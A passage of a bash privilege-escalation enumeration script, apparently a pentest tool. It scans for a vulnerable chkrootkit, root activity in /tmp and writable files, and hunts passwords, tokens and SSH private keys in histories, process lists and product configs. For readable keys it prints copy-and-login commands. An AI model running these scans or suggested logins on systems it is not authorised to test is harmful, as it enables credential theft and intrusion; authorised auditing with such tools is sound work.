You own the directory, so these can be renamed or replaced whoever made them. If a root
process comes back for them (compare timestamps, or re-run with --watch) that is a way in." \
            "ls -la --time-style=full-iso $(dirname "$(printf '%s\n' "$ROOT_IN_MINE" | head -1 | awk '{print $NF}')")"
    fi

    ROOT_IN_TMP=$(timeout 10 find /tmp /var/tmp /dev/shm -xdev -maxdepth 2 -user root -type f -mmin -1440 \
        -not -path '*/systemd-private-*' -not -path '*/snap*' -not -path '*/.X11-unix/*' -not -name '.X*-lock' \
        -exec ls -ld {} + 2>/dev/null | head -15)
    if [ -n "$ROOT_IN_TMP" ]; then
        add_finding INFO "Root-owned files written to /tmp in the last 24h" \
            "$(printf '%s\n' "$ROOT_IN_TMP" | cap_list 8)
A root process using a world-writable directory; see what creates these." \
            "ls -la --time-style=full-iso /tmp /var/tmp /dev/shm"
    fi
fi

# ============== ROOT-RUN SCANNERS WITH KNOWN FLAWS =================
# Software that is not in GTFOBins but runs as root from cron.
CHK_BIN=$(command -v chkrootkit 2>/dev/null)
if [ -z "$CHK_BIN" ]; then
    for c in /usr/sbin/chkrootkit /usr/local/sbin/chkrootkit /usr/local/bin/chkrootkit \
        /usr/lib/chkrootkit/chkrootkit /usr/local/chkrootkit/chkrootkit /opt/chkrootkit*/chkrootkit; do
        [ -f "$c" ] && { CHK_BIN="$c"; break; }
    done
fi
CHK_CRON=$(grep -rlsE 'chkrootkit' /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily \
    /etc/cron.weekly /etc/cron.monthly /etc/systemd/system 2>/dev/null | head -5)
# Report files left behind by a run (the bracket keeps this script itself
# from matching its own pattern).
CHK_OUT=$(timeout 10 find "$HOME" /tmp /var/tmp /opt /srv /var/log -xdev -maxdepth 3 -type f \
    -size -300k -readable 2>/dev/null | head -400 | tr '\n' '\0' \
    | xargs -0 -r grep -lsI -m1 -E '^ROOTDIR[ ]is `|^Checking `(amd|chsh|cron)'"'"'\.\.\.' 2>/dev/null | head -5)
if [ -n "$CHK_BIN" ] || [ -n "$CHK_CRON" ] || [ -n "$CHK_OUT" ]; then
    CHK_VER=""
    if [ -n "$CHK_BIN" ] && [ -r "$CHK_BIN" ]; then
        CHK_VER=$(grep -m1 -oE "CHKROOTKIT_VERSION=['\"]?[0-9]+\.[0-9]+[a-z]?" "$CHK_BIN" 2>/dev/null \
            | grep -oE '[0-9]+\.[0-9]+[a-z]?')
    fi
    CHK_DETAIL="binary:  ${CHK_BIN:-(not visible to you)}
version: ${CHK_VER:-(unknown)}
cron:    ${CHK_CRON:-(no reference in the crontabs you can read)}"
    [ -n "$CHK_OUT" ] && CHK_DETAIL="${CHK_DETAIL}
output found in:
$(printf '%s\n' "$CHK_OUT" | sed 's/^/  /')"
    if [ -e /tmp/update ]; then
        CHK_DETAIL="${CHK_DETAIL}
/tmp/update exists: $(ls -ld /tmp/update 2>/dev/null)"
    else
        CHK_DETAIL="${CHK_DETAIL}
/tmp/update does not exist"
    fi
    CHK_CMDS="chkrootkit -V 2>&1
grep -rn chkrootkit /etc/cron* 2>/dev/null
ls -la /tmp/update
mount | grep -E ' /tmp '
searchsploit chkrootkit"
    if [ -n "$CHK_VER" ] && ! ver_lt "$CHK_VER" "0.50"; then
        add_finding INFO "chkrootkit $CHK_VER is installed (not in the CVE-2014-0476 range)" \
            "$CHK_DETAIL" "$CHK_CMDS"
    elif [ -n "$CHK_VER" ]; then
        add_finding HIGH "chkrootkit $CHK_VER is older than 0.50 (CVE-2014-0476)" \
            "$CHK_DETAIL
Versions before 0.50 execute the file /tmp/update as root on every run." \
            "$CHK_CMDS"
    else
        add_finding MED "chkrootkit is in use, version unknown (check CVE-2014-0476)" \
            "$CHK_DETAIL
Versions before 0.50 execute the file /tmp/update as root on every run." \
            "$CHK_CMDS"
    fi
fi

SCANNERS=""
for t in rkhunter lynis tiger aide tripwire clamscan logwatch; do
    tb=$(command -v "$t" 2>/dev/null) || continue
    tv=$("$t" --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+(\.[0-9]+)?' | head -1)
    SCANNERS="${SCANNERS}${tb}  ${tv:+version $tv}
"
done
if [ -n "$SCANNERS" ]; then
    add_finding INFO "Maintenance/security tools that usually run as root from cron" \
        "$(printf '%s' "$SCANNERS" | grep -v '^$' | cap_list 8)
Not in GTFOBins. Check each version against known CVEs." \
        "grep -rnE 'rkhunter|lynis|tiger|aide|tripwire|clamscan|logwatch' /etc/cron* 2>/dev/null
searchsploit rkhunter"
fi

# =========================== ANOMALIES =============================
# / belongs to root. Anything there owned by someone else was put there on
# purpose and is usually part of the intended path.
ROOT_ODD=$(find / -mindepth 1 -maxdepth 1 ! -user root -exec ls -ld {} + 2>/dev/null)
if [ -n "$ROOT_ODD" ]; then
    add_finding MED "Entries directly under / not owned by root" \
        "$(printf '%s\n' "$ROOT_ODD" | cap_list 10)" \
        "ls -la /"
fi

ROOT_NONSTD=""
EXTRA_ROOTS=""
for e in /* /.[!.]*; do
    [ -e "$e" ] || continue
    case "${e#/}" in
        bin|boot|dev|etc|home|lib|lib32|lib64|libx32|lost+found|media|mnt|opt|proc|root|run\
        |sbin|snap|srv|sys|tmp|usr|var|cdrom|swapfile|swap.img|initrd.img*|vmlinuz*\
        |bin.usr-is-merged|sbin.usr-is-merged|lib.usr-is-merged|.dockerenv|.autorelabel) continue ;;
    esac
    [ -d "$e" ] && [ -r "$e" ] && [ ! -L "$e" ] && case "$e" in /nix|/old_root|/lost+found) ;; *) EXTRA_ROOTS="$EXTRA_ROOTS $e" ;; esac
    ROOT_NONSTD="${ROOT_NONSTD}$(ls -ld "$e" 2>/dev/null)
"
done
if [ -n "$ROOT_NONSTD" ]; then
    add_finding INFO "Non-standard entries directly under /" \
        "$(printf '%s' "$ROOT_NONSTD" | grep -v '^$' | cap_list 10)" \
        "ls -la /"
fi

# Port knocking explains "the port is filtered from outside" situations.
KNOCK_CONF=""
for kc in /etc/knockd.conf /etc/knockd/knockd.conf; do
    [ -e "$kc" ] && { KNOCK_CONF="$kc"; break; }
done
if [ -n "$KNOCK_CONF" ] || command -v knockd >/dev/null 2>&1 \
    || ps -eo args= 2>/dev/null | grep -q '[k]nockd'; then
    if [ -n "$KNOCK_CONF" ] && [ -r "$KNOCK_CONF" ]; then
        KNOCK_DETAIL=$(grep -iE '^\[|sequence|command|seq_timeout' "$KNOCK_CONF" 2>/dev/null | head -20)
    else
        KNOCK_DETAIL="${KNOCK_CONF:-no config file found} (not readable by you)"
    fi
    add_finding MED "Port knocking (knockd) is set up on this host" \
        "$KNOCK_DETAIL
Services may be hidden behind a knock sequence; the commands knockd runs
on a knock are run as root." \
        "cat ${KNOCK_CONF:-/etc/knockd.conf}
cat /etc/default/knockd 2>/dev/null"
fi

# ====================== PROCESS WATCH (opt-in) =====================
# Files appearing on a schedule mean a root job you cannot see in any
# crontab. Polling the process list is the read-only way to catch it.
if [ "$WATCH" -gt 0 ]; then
    echo "watching the process list for ${WATCH}s ..." >&2
    ps_root() {
        ps -eo user=,args= 2>/dev/null | awk '$1=="root"' \
            | grep -vE '\]$|<defunct>$|ps -eo|gtfo-check|sleep [0-9.]+$' | cut -c1-200 | sort -u
    }
    PS_BASE=$(ps_root)
    PS_SEEN=""
    WATCH_END=$(( $(date +%s) + WATCH ))
    while [ "$(date +%s)" -lt "$WATCH_END" ]; do
        PS_SEEN=$(printf '%s\n%s\n' "$PS_SEEN" "$(ps_root)" | sort -u)
        sleep 0.5 2>/dev/null || sleep 1
    done
    PS_NEW=$(printf '%s\n' "$PS_SEEN" | grep -v '^$' | grep -vxF -- "$PS_BASE")
    if [ -n "$PS_NEW" ]; then
        add_finding MED "Root processes that started during the ${WATCH}s watch" \
            "$(printf '%s\n' "$PS_NEW" | cap_list 15)
Scheduled root activity. Processes shorter than half a second can be missed." \
            ""
    fi
fi

# ======================== WRITABLE FILES ===========================
if [ "$IS_ROOT" -eq 0 ]; then
    WRITABLE_CACHE=$(timeout 30 find /etc /opt /var /usr/local /srv /root -writable -type f ! -user "$ME" \
        ! -path "/var/lib/*" ! -path "/var/cache/*" ! -path "/var/log/*" ! -path "/var/tmp/*" \
        2>/dev/null | head -25)
    [ -n "$WRITABLE_CACHE" ] && add_finding MED "Writable files owned by other users" \
        "$(echo "$WRITABLE_CACHE" | cap_list 10)
Not tied to a privileged job by this list alone. Files that root runs or reads are reported
separately with the reason; the rest matters when something privileged consumes them." ""
fi

ps_snap
# ========================= CREDENTIALS =============================
# keyword = value, keyword: value, and the quoted forms PHP and arrays use:
# define('DB_PASSWORD', 'x')  /  'password' => 'x'
CRED_KEYS="password|passwd|passphrase|pwd|secret|token|api[_-]?key|[a-z_-]*pass|credential|jwt[_-]?(secret|key)|signing[_-]?key|secret[_-]?key|access[_-]?key|encryption[_-]?key|hash[_-]?salt|auth[_-]?(token|key|pass)"
CRED_RE="($CRED_KEYS)[\"']?[[:space:]]*([=:][[:space:]]*[^[:space:]#]|(,|=>)[[:space:]]*[\"'][^\"'])|requirepass[[:space:]]+[^[:space:]]|--password[= ][^[:space:]]|[a-z][a-z0-9+.-]*://[^:/@[:space:]\"']+:[^@/[:space:]\"']{3,}@|<[^>/]*(password|passwd|secret)[^>]*>[^<[:space:]]{3,}<|passw(or)?d[[:space:]]+(is|was)[[:space:]:=]+[^[:space:]]|(mysqli?_connect|new mysqli|new PDO|pg_connect|pymysql\.connect|psycopg2\.connect|mysql\.connector\.connect)[[:space:]]*\\([^)]*[\"'][^\"']+[\"']|^[[:space:]]*(createUser|rwcommunity|rocommunity|rwuser)[[:space:]]+[^[:space:]]+|:[[:space:]]*[\"'][A-Za-z0-9_.-]{2,32}:[^\"':/[:space:]][^\"':[:space:]]{5,}[\"']"
# NOPASSWD: is sudoers syntax, not a credential — without it every
# "NOPASSWD:ALL" line matches CRED_RE via the "passwd" substring.
NOISE_RE='^([0-9]+:)?[[:space:]]*(#|//|\*|;|--)|[=:][[:space:]]*["'"'"']?(true|false|null|none|disabled|enabled|yes|no|on|off|[0-9]{1,3})["'"'"']?[[:space:];,]*$|[=:][[:space:]]*\$[({]|[=:][[:space:]]*["'"'"']?/[A-Za-z0-9_./-]+["'"'"']?[[:space:];,]*$|example|changeme|placeholder|your_|xxxx|\$\{|<%=|REPLACE|NOPASSWD|PASSWD[[:space:]]*:[[:space:]]*(ALL|NONE)'

for cf in "$HOME/.bash_history" "$HOME/.zsh_history" "$HOME/.mysql_history" \
    "$HOME/.psql_history" "$HOME/.my.cnf" "/etc/shadow.bak" "/etc/passwd.bak" \
    "/etc/openvpn/auth.txt" "/etc/ppp/chap-secrets" "/etc/ppp/pap-secrets"; do
    [ -r "$cf" ] && [ -f "$cf" ] && [ -s "$cf" ] || continue
    HITS=$(grep -inE "$CRED_RE" "$cf" 2>/dev/null | grep -vEi "$NOISE_RE" | head -5)
    if [ -n "$HITS" ]; then
        add_finding HIGH "Credentials in $cf" "$(echo "$HITS" | sed 's/^/  /')" "cat $cf"
    else
        HL=$(grep -nE '(^|[[:space:]])(sudo|su|ssh|sshpass|mysql|psql|mongo|redis-cli|curl|wget|ftp|scp|openssl|htpasswd|useradd|chpasswd|passwd|export|zip|7z|gpg|docker|kubectl|git clone)[[:space:]]' "$cf" 2>/dev/null | tail -8 | cut -c1-170)
        add_finding INFO "Readable history/secret file: $cf" "${HL:+$(printf '%s\n' "$HL" | sed 's/^/  /')
A password typed where a command was expected, or passed as an argument, ends up here.}" "cat $cf"
    fi
done

# Secrets passed on a command line are readable by every user via /proc.
PS_CREDS=$(ps -eo user=,args= 2>/dev/null \
    | grep -iE '(password|passwd|pwd|secret|token|api[_-]?key|pass)[=:][^[:space:]]|MYSQL_PWD=|PGPASSWORD=|(mysql|mysqldump|mariadb|sshpass|mongo|mongosh)[^|]*[[:space:]]-p[^[:space:]-]{3,}|[[:space:]]-u[[:space:]]*[^[:space:]:]+:[^[:space:]]{3,}|--(password|pass|token|secret|api-key)[= ][^[:space:]]|[a-z]+://[^:/@[:space:]]+:[^@/[:space:]]{3,}@' \
    | grep -viE 'gtfo-check|grep -|ps -eo|docker-proxy' | head -8)
[ -n "$PS_CREDS" ] && add_finding HIGH "Credentials visible in a process command line" \
    "$(printf '%s\n' "$PS_CREDS" | cut -c1-150 | cap_list 8)" \
    "ps -eo user=,args= | grep -iE 'passw|secret|token'"

# Decide by content, not by name: a name match on *key* reports
# authorized_keys as a private key and misses keys with unusual names.
KEYS_SEEN=" "
for keydir in $( { awk -F: '$6 != "" && $6 != "/" {print $6 "/.ssh"}' /etc/passwd 2>/dev/null; ls -d /home/*/.ssh /root/.ssh 2>/dev/null; } | sort -u); do
    [ -d "$keydir" ] || continue
    for keyfile in "$keydir"/*; do
        [ -f "$keyfile" ] && [ -r "$keyfile" ] || continue
        head -c 300 "$keyfile" 2>/dev/null | grep -q 'PRIVATE KEY' || continue
        KEYS_SEEN="${KEYS_SEEN}$keyfile "
        kuser=$(awk -F: -v h="${keydir%/.ssh}" '$6==h {print $1; exit}' /etc/passwd 2>/dev/null)
        [ -n "$kuser" ] || kuser=$(echo "$keyfile" | awk -F/ '{print $3}')
        kowner=$(stat -c '%U' "$keyfile" 2>/dev/null)
        if [ "$kowner" = "$ME" ] && [ "$IS_ROOT" -eq 0 ]; then
            # Your own key is not an escalation, but it may open other hosts.
            add_finding INFO "Your own SSH private key: $keyfile" \
                "Check where else this key is accepted" \
                "cat ${keydir}/known_hosts 2>/dev/null"
            continue
        fi
        add_finding CRIT "Readable SSH private key: $keyfile" \
            "Owner: $(stat -c '%U:%G' "$keyfile" 2>/dev/null)" \
            "cp $keyfile /tmp/k && chmod 600 /tmp/k
ssh -i /tmp/k $kuser@127.0.0.1"
    done
done

# In source code a keyword followed by "=" is usually a parameter, not a
# secret, so there only a quoted literal or a password on a command line counts.
CODE_CRED_RE="($CRED_KEYS)[A-Za-z0-9_]*[\"']?[[:space:]]*([=:]|,|=>)[[:space:]]*[\"'][^\"'\$<{ ][^\"']{3,}[\"']|auth[[:space:]]*=[[:space:]]*\\([[:space:]]*[\"'][^\"']+[\"'][[:space:]]*,[[:space:]]*[\"'][^\"']+[\"']|[a-z][a-z0-9+.-]*://[^:/@[:space:]\"'\$]+:[^@/[:space:]\"'\$]{3,}@|(mysqli?_connect|new mysqli|new PDO|pg_connect|pymysql\.connect|psycopg2\.connect|mysql\.connector\.connect)[[:space:]]*\\([^)]*[\"'][^\"']+[\"']|passw(or)?d[[:space:]]+(is|was)[[:space:]:=]+[^[:space:]]|(zip|unzip)[^|]* -P[[:space:]]*[^[:space:]\$]{3,}|7z[^|]* -p[^[:space:]\$]{3,}|curl[^|]* (-u|--user)[[:space:]]+[^[:space:]:\$]+:[^[:space:]\$]{3,}|openssl[^|]* (-k|-pass pass:)[[:space:]]*[^[:space:]\$]{3,}|^[[:space:]]*(export[[:space:]]+)?[A-Za-z0-9_]*(PASS|PASSWORD|PASSWD|SECRET|TOKEN|APIKEY|API_KEY)[A-Za-z0-9_]*=[^\$[:space:]\"'(][^[:space:]]{3,}|--password[= ][^\$[:space:]]|(mysql|mysqldump|mariadb|sshpass)[^|]*[[:space:]]-p[\"']?[^[:space:]\$\"'-][^[:space:]]{3,}"
# config files with real credential values. Newest first, so that the
# caps cut off stale vendor files rather than the application's own config.
GRP_READ=""
if [ "$IS_ROOT" -eq 0 ]; then
    # shellcheck disable=SC2086
    GRP_READ=$(timeout 15 find /etc /opt /srv /var/www /usr/local /boot /var/backups /var/log /home /mnt /usr/bin /usr/sbin $EXTRA_ROOTS \
        -xdev -maxdepth 6 -type f -readable ! -user "$ME" ! -perm -o+r ! -path '*/.cache/*' ! -path '*/node_modules/*' \
        ! -path "$HOME/*" 2>/dev/null | head -40)
fi
CRED_FILES=$(
    {
        # shellcheck disable=SC2086
        timeout 25 find /var/www /opt /srv /home /etc /usr/local /var/backups /mnt /root /var/lib $EXTRA_ROOTS -maxdepth 7 -type f -readable -size -600k \( \
            -name '.env' -o -name '.env.*' -o -name '*.env' -o -name 'wp-config.php*' -o -name 'configuration.php*' \
            -o -name 'config*.php*' -o -name 'settings.php' -o -name 'LocalSettings.php' -o -name 'db.php' \
            -o -name 'database.*' -o -name 'settings.py' -o -name 'local_settings.py' -o -name 'appsettings*.json' \
            -o -name 'application*.properties' -o -name 'application*.yml' -o -name '.my.cnf' -o -name '*.cnf' \
            -o -name '.pgpass' -o -name '.netrc' -o -name '.git-credentials' -o -name 'credentials' \
            -o -name 'credentials.*' -o -name 'secrets.*' -o -name '.htpasswd' -o -name 'tomcat-users.xml' \
            -o -name 'docker-compose*.yml' -o -name '.npmrc' -o -name '.pypirc' -o -name '*.cfg' -o -name '*.ini' \
            -o -name '.env*' -o -name '*.properties' -o -name '*.conf.php' -o -name '*conf*.php' -o -name 'application*.yaml' \
            -o -name 'hibernate.cfg.xml' -o -name 'context.xml' -o -name 'server.xml' -o -name 'persistence.xml' \
            -o -name 'db.json' -o -name 'config.py' -o -name 'config.json' -o -name 'config.yml' -o -name 'config.yaml' \
            -o -name 'config.inc' -o -name 'settings.json' -o -name 'secrets' -o -name '*.secret' -o -name 'wp-config*' \
            -o -name 'snmpd.conf' -o -name 'snmp.conf' -o -name 'config' -o -name '*.rc' -o -name 'rsyncd.secrets' -o -name 'rsyncd.conf' \
            -o -name 'smb.conf' -o -name 'ftpusers' -o -name 'vsftpd*.conf' -o -name 'proftpd.conf' -o -name 'pg_hba.conf' \
            -o -name 'redis.conf' -o -name 'mongod.conf' -o -name 'my.cnf' -o -name 'debian.cnf' -o -name '*.pgpass' -o -name 'auth.json' \) \
            ! -path '/var/lib/dpkg/*' ! -path '/var/lib/apt/*' ! -path '/var/lib/snapd/*' ! -path '/var/lib/systemd/*' \
            ! -path '*/node_modules/*' ! -path '/etc/ssl/*' ! -path '/etc/alternatives/*' ! -path '*/.git/objects/*' \
            ! -path '*/site-packages/*' ! -path '*/dist-packages/*' ! -path '/usr/local/lib/scan/*' \
            ! -path '*/third_party/*' ! -path '*/vendor/*' ! -path '*/testdata/*' ! -path '*/tests/*' \
            ! -name '*.py' ! -name '*.js' ! -name '*.ts' ! -name '*.go' ! -name '*.rb' ! -name '*.java' \
            ! -name '*.c' ! -name '*.h' ! -name '*.md' ! -name '*.html' ! -name '*.rst' \
            -printf '%T@ %p\n' 2>/dev/null
        # application and maintenance code outside the system directories
        # shellcheck disable=SC2086
        timeout 20 find /var/www /opt /srv /usr/local/bin /usr/local/sbin /usr/local/etc /etc/default /etc/cron.d /etc/cron.daily $EXTRA_ROOTS \
            -maxdepth 7 -type f -readable -size -200k \( -name '*.conf' -o -name '*.yml' -o -name '*.yaml' -o -name '*.json' \
            -o -name '*.xml' -o -name '*.sh' -o -name '*.py' -o -name '*.pl' -o -name '*.php' -o -name '*.rb' \
            -o -name '*.properties' -o -name '*.txt' -o ! -name '*.*' \) \
            ! -path '*/node_modules/*' ! -path '*/site-packages/*' ! -path '*/dist-packages/*' ! -path '*/.git/*' \
            ! -path '*/vendor/*' ! -path '/usr/local/lib/scan/*' -newer /etc/hostname \
            -printf '%T@ %p\n' 2>/dev/null
        # /etc files changed after the system was installed are the admin's own
        timeout 15 find /etc -maxdepth 4 -type f -readable -size -200k -newer /etc/os-release \
            ! -path '/etc/ssl/*' ! -path '/etc/alternatives/*' ! -path '/etc/ca-certificates/*' ! -name '*.pem' ! -name '*.crt' \
            ! -name 'ld.so.cache' ! -name 'passwd*' ! -name 'group*' ! -name 'shadow*' ! -name 'gshadow*' ! -name 'subuid*' ! -name 'subgid*' \
            ! -name 'mtab' ! -name 'machine-id' ! -name 'hostname' ! -name 'hosts' ! -name 'resolv.conf' ! -name 'fstab' ! -name 'nsswitch.conf' \
            ! -path '/etc/pam.d/*' ! -path '/etc/sudoers*' ! -path '/etc/apt/*' ! -path '/etc/systemd/*' ! -path '/etc/polkit-1/*' \
            -printf '%T@ %p\n' 2>/dev/null | sort -rn | head -150
        # scripts and configs named on the command lines of running services
        ps -eo args= 2>/dev/null | tr ' =' '\n\n' | grep '^/' | sort -u | while IFS= read -r pa; do
            case "$pa" in /usr/bin/*|/usr/sbin/*|/bin/*|/sbin/*|/usr/lib/*|/lib/*|/proc/*|/dev/*|/usr/local/lib/scan/*) continue ;; esac
            [ -f "$pa" ] && [ -r "$pa" ] && [ "$(stat -c %s "$pa" 2>/dev/null || echo 9999999)" -lt 300000 ] && printf '9999999998 %s\n' "$pa"
        done
        # files kept from the public but readable by you come first
        printf '%s\n' "$GRP_READ" | while IFS= read -r gf; do
            [ -n "$gf" ] && [ "$(stat -c %s "$gf" 2>/dev/null || echo 9999999)" -lt 600000 ] && printf '9999999999 %s\n' "$gf"
        done
        # files that root units load as environment
        # shellcheck disable=SC2046
        for ef in $(grep -rhsiE '^[[:space:]]*EnvironmentFile[[:space:]]*=' /etc/systemd/system /usr/lib/systemd/system 2>/dev/null \
            | cut -d= -f2- | sed 's/^[[:space:]]*-*//' | sort -u); do
            [ -f "$ef" ] && [ -r "$ef" ] && printf '9999999999 %s\n' "$ef"
        done
    } | sort -rn | cut -d' ' -f2- | awk '!seen[$0]++' | head -400)

# Configuration of well-known products: where each keeps its credentials
# and the settings that turn it into a way up. Reported per file, with the
# lines that matter, instead of leaving them to the generic search.
PROD_SEEN=" "
prod_cfg() {   # FILE PRODUCT LINE-REGEX WHY
    local f="$1" prod="$2" re="$3" why="$4" lines sev=MED
    [ -f "$f" ] && [ -r "$f" ] && [ -s "$f" ] || return
    case "$PROD_SEEN" in *" $f "*) return ;; esac
    lines=$(grep -naiE "$re" "$f" 2>/dev/null | grep -avE '^[0-9]+:[[:space:]]*(#|//|;|\*)' | head -8 | cut -c1-170)
    [ -n "$lines" ] || return
    PROD_SEEN="${PROD_SEEN}$f "
    printf '%s\n' "$lines" | grep -qiE 'pass|secret|token|psk|bindpw|authtok|community|anon[a-z_]*[[:space:]]*=[[:space:]]*(yes|on|true)|AlwaysAllow|exec|trust|skip-grant|private|hvs\.|s\.[A-Za-z0-9]{20}' && sev=HIGH
    add_finding "$sev" "$prod configuration you can read: $f" \
        "$(ls -l "$f" 2>/dev/null | awk '{print $1, $3":"$4}')
$(printf '%s\n' "$lines" | sed 's/^/  /')
$why
$(reuse_hint)" "cat $f"
}
if [ "$IS_ROOT" -eq 0 ]; then
    for f in /etc/passbolt/passbolt.php /var/www/*/config/passbolt.php /var/www/passbolt/config/passbolt.php; do
        prod_cfg "$f" "Passbolt" "'(username|password|database|host)'[[:space:]]*=>|fingerprint|private|public" \
            "Passbolt's database login, and the path of the server GPG key. The database holds every user's encrypted secrets."
    done
    for f in /var/www/*/include/config.php /var/www/*/*/include/config.php /usr/share/cacti/site/include/config.php /etc/cacti/debian.php; do
        prod_cfg "$f" "Cacti" '\$database_(username|password|default|hostname)|\$(dbuser|dbpass|dbname)' "Cacti's database login. The user table in that database holds the web logins."
    done
    for f in /var/www/*/sites/default/settings.php /var/www/*/*/sites/default/settings.php /var/www/sites/default/settings.php; do
        prod_cfg "$f" "Drupal" "'(database|username|password|host)'[[:space:]]*=>|hash_salt|^\\\$db_url" "Drupal's database login. The users table holds the site password hashes."
    done
    for f in /var/www/*/configuration.php /var/www/*/*/configuration.php; do
        prod_cfg "$f" "Joomla" 'public \$(user|password|db|host|secret|smtppass)' "Joomla's database login and secret."
    done
    for f in /var/www/*/LocalSettings.php /var/www/*/*/LocalSettings.php /etc/mediawiki/LocalSettings.php; do
        prod_cfg "$f" "MediaWiki" '\$wg(DBuser|DBpassword|DBname|DBserver|SecretKey|UpgradeKey)' "MediaWiki's database login and secret keys."
    done
    for f in /etc/mosquitto/mosquitto.conf /etc/mosquitto/conf.d/*.conf; do
        prod_cfg "$f" "Mosquitto (MQTT)" '^[[:space:]]*(allow_anonymous|password_file|acl_file|listener|user|bind_address)' \
            "allow_anonymous true means anyone local can subscribe to every topic (#) and publish. Messages on a broker often carry credentials, keys or commands for the service that listens."
    done
    for f in /etc/logstash/startup.options /etc/default/logstash; do
        prod_cfg "$f" "Logstash" '^[[:space:]]*(LS_USER|LS_GROUP)' "The account Logstash runs as. As root, every pipeline action is a root action."
    done
    for f in /etc/logstash/conf.d/*.conf /etc/logstash/*.conf; do
        prod_cfg "$f" "Logstash pipeline" 'exec[[:space:]]*\{|command[[:space:]]*=>|path[[:space:]]*=>|match[[:space:]]*=>|password|codec' \
            "An exec output or filter runs a command built from the event. If the input 'path =>' is a place you can write, a file whose content matches the pattern is a command run as the Logstash account."
    done
    for f in /var/lib/kubelet/config.yaml /etc/kubernetes/kubelet.conf /etc/kubernetes/kubelet/kubelet-config.json; do
        prod_cfg "$f" "kubelet" 'anonymous|enabled:|mode:|readOnlyPort|authentication|authorization|webhook' \
            "anonymous enabled with authorization mode AlwaysAllow means the kubelet API (port 10250) lists pods and runs commands in them without credentials."
    done
    for f in "$HOME/.vault-token" /home/*/.vault-token /root/.vault-token; do
        prod_cfg "$f" "HashiCorp Vault token" '.' "A Vault login token. With VAULT_ADDR it reads secrets, and can issue SSH one-time passwords or certificates if such a role exists (vault secrets list, vault read ssh/roles/...)."
    done
    for f in /etc/openmediavault/config.xml; do
        prod_cfg "$f" "OpenMediaVault" '<(password|username|name|sshpubkey|sshcertificate)>' "OpenMediaVault's central config. Members of its config group can change it, and omv-salt / omv-rpc apply it as root."
    done
    for f in /etc/mongod.conf /etc/mongodb.conf; do
        prod_cfg "$f" "MongoDB" 'authorization|^[[:space:]]*auth[[:space:]]*=|bindIp|bind_ip|port' "Without an uncommented 'authorization: enabled' (or auth = true) the database needs no login."
    done
    for f in /etc/redis/redis.conf /etc/redis.conf /etc/redis/*.conf; do
        prod_cfg "$f" "Redis" '^[[:space:]]*(requirepass|protected-mode|bind|dir|dbfilename|unixsocket|unixsocketperm|rename-command|masterauth)' \
            "requirepass is the password if set. Redis can write a file named dbfilename into dir as the account it runs as."
    done
    for f in /etc/rsyncd.conf; do
        prod_cfg "$f" "rsync daemon" '^[[:space:]]*(\[|uid|gid|read only|path|auth users|secrets file|hosts allow)' "A module with 'read only = no' and uid = root writes files as root into its path."
    done
    for f in /etc/tomcat*/tomcat-users.xml /opt/tomcat*/conf/tomcat-users.xml /usr/share/tomcat*/conf/tomcat-users.xml /var/lib/tomcat*/conf/tomcat-users.xml /usr/local/tomcat/conf/tomcat-users.xml; do
        prod_cfg "$f" "Tomcat users" 'username=|password=|roles=' "Tomcat manager logins. A manager-script or manager-gui role can deploy code as the Tomcat account."
    done
    for f in /etc/grafana/grafana.ini; do
        prod_cfg "$f" "Grafana" '^[[:space:]]*(admin_user|admin_password|secret_key|password|url|type|path)[[:space:]]*=' "Grafana admin login and database location (grafana.db holds user hashes and data-source passwords)."
    done
    for f in /etc/zabbix/zabbix_server.conf /etc/zabbix/web/zabbix.conf.php /etc/zabbix/zabbix_agentd.conf; do
        prod_cfg "$f" "Zabbix" 'DBPassword|DBUser|DBName|\$DB\[|EnableRemoteCommands|AllowKey|UserParameter|AllowRoot' "Zabbix database login. AllowRoot=1 with remote commands or UserParameter means commands run as root."
    done
    for f in /etc/phpmyadmin/config-db.php /etc/phpmyadmin/config.inc.php; do
        prod_cfg "$f" "phpMyAdmin" 'dbpass|dbuser|controlpass|controluser|blowfish_secret' "phpMyAdmin's control user for the database server."
    done
    for f in /etc/postfix/sasl_passwd /etc/exim4/passwd.client /etc/msmtprc /etc/ssmtp/ssmtp.conf /etc/mail.rc; do
        prod_cfg "$f" "Mail relay" 'pass|auth|user|login|^[^#[:space:]]+[[:space:]]*:[^:]+:' "Login for the outgoing mail relay, often a real mailbox or domain account."
    done
    for f in /etc/nslcd.conf /etc/ldap.conf /etc/ldap/ldap.conf /etc/pam_ldap.conf /etc/sssd/sssd.conf /etc/openldap/ldap.conf; do
        prod_cfg "$f" "LDAP client" 'bindpw|bindpasswd|binddn|rootbinddn|ldap_default_authtok|ldap_default_bind_dn|^[[:space:]]*(uri|base)[[:space:]]' "The directory bind account. It can usually read every user, and is often a reused or privileged account."
    done
    for f in /etc/ipsec.secrets /etc/swanctl/swanctl.conf /etc/strongswan/ipsec.secrets /etc/racoon/psk.txt; do
        prod_cfg "$f" "IPsec" 'PSK|secret|RSA|EAP|XAUTH|^[^#]' "VPN pre-shared keys and logins."
    done
    for f in /etc/NetworkManager/system-connections/* /etc/wpa_supplicant/*.conf /etc/wpa_supplicant.conf; do
        prod_cfg "$f" "Network connection" 'psk=|password=|identity=|ssid=|wep-key' "Saved Wi-Fi/VPN credentials."
    done
    for f in /etc/openvpn/*.conf /etc/openvpn/*/*.conf /etc/openvpn/*.txt /etc/openvpn/auth*; do
        prod_cfg "$f" "OpenVPN" 'auth-user-pass|askpass|^[[:space:]]*(key|secret|remote|up|down|script-security)[[:space:]]|^[^#[:space:]]+$' "VPN credentials and key paths. 'up'/'down' scripts run as root."
    done
    for f in /etc/ansible/hosts /etc/ansible/ansible.cfg "$HOME/.ansible.cfg" /etc/ansible/group_vars/* /etc/ansible/host_vars/*; do
        prod_cfg "$f" "Ansible" 'ansible_(ssh_|become_)?pass|ansible_user|ansible_become|vault_password_file|become_|remote_user' "Ansible inventory logins: accounts on this and other machines, often with become=root."
    done
    for f in /etc/docker/daemon.json; do
        prod_cfg "$f" "Docker daemon" 'hosts|tcp://|userns|insecure|group' "A tcp:// host without TLS is the Docker API open to whoever can reach it; 'group' is who may use the socket."
    done
    for f in /etc/postgresql/*/main/pg_hba.conf /var/lib/pgsql/data/pg_hba.conf /var/lib/postgresql/data/pg_hba.conf; do
        prod_cfg "$f" "PostgreSQL access rules" '^[[:space:]]*(local|host)[a-z]*[[:space:]].*trust' "'trust' lets the listed clients log in as any database user, the postgres superuser included, without a password."
    done
